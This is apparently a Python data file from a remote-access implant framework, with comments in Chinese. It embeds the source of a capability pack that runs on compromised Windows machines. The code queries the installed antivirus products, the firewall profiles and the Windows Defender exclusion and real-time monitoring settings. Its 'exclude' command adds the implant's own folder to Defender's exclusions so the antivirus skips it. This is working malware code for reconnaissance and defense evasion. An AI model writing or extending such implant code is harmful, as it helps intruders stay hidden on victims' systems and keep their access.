# -*- coding: utf-8 -*-
"""能力包 av 的植入体侧源码字符串（数据文件，由 plugins.py 引用）。"""

# ---------------------------------------------------------------- 安全环境 --
_PACK_AV = r'''
import subprocess, os

def _av(ex, args, emit):
    """列出已注册的杀软产品（走 WMI）。"""
    ps = ("Get-CimInstance -Namespace root/SecurityCenter2 "
          "-ClassName AntiVirusProduct | "
          "Select-Object displayName,productState,pathToSignedProductExe | Format-List")
    try:
        out = subprocess.check_output(
            ["powershell", "-NoProfile", "-NonInteractive", "-Command", ps],
            stderr=subprocess.STDOUT, timeout=30)
        emit(out)
    except Exception as e:
        emit(("查询失败: %s\n" % e).encode(), status=3)


def _fw(ex, args, emit):
    try:
        out = subprocess.check_output(
            ["netsh", "advfirewall", "show", "allprofiles"],
            stderr=subprocess.STDOUT)
        emit(out)
    except Exception as e:
        emit(("防火墙查询失败: %s\n" % e).encode(), status=3)


def _defender(ex, args, emit):
    ps = ("$p = Get-MpPreference; "
          "Write-Output ('ExclusionPath: ' + ($p.ExclusionPath -join '; ')); "
          "Write-Output ('ExclusionExtension: ' + ($p.ExclusionExtension -join '; ')); "
          "Write-Output ('ExclusionProcess: ' + ($p.ExclusionProcess -join '; ')); "
          "Write-Output ('DisableRealtimeMonitoring: ' + $p.DisableRealtimeMonitoring)")
    try:
        out = subprocess.check_output(
            ["powershell", "-NoProfile", "-NonInteractive", "-Command", ps],
            stderr=subprocess.STDOUT, timeout=30)
        emit(out)
    except Exception as e:
        emit(("Defender 查询失败: %s\n" % e).encode(), status=3)


def _exclude(ex, args, emit):
    """把自己所在目录加进 Defender 排除项（需管理员）。"""
    d = args.get("dir") or os.path.dirname(os.path.abspath(ex.cfg.get("_self", ".")))
    ps = "Add-MpPreference -ExclusionPath '%s'" % d.replace("'", "''")
    try:
        subprocess.check_output(
            ["powershell", "-NoProfile", "-NonInteractive", "-Command", ps],
            stderr=subprocess.STDOUT, timeout=30)
        emit(("已加入排除: %s\n" % d).encode())
    except Exception as e:
        emit(("添加排除失败: %s\n" % e).encode(), status=3)


COMMANDS = {"av": _av, "firewall": _fw, "defender": _defender, "exclude": _exclude}
'''
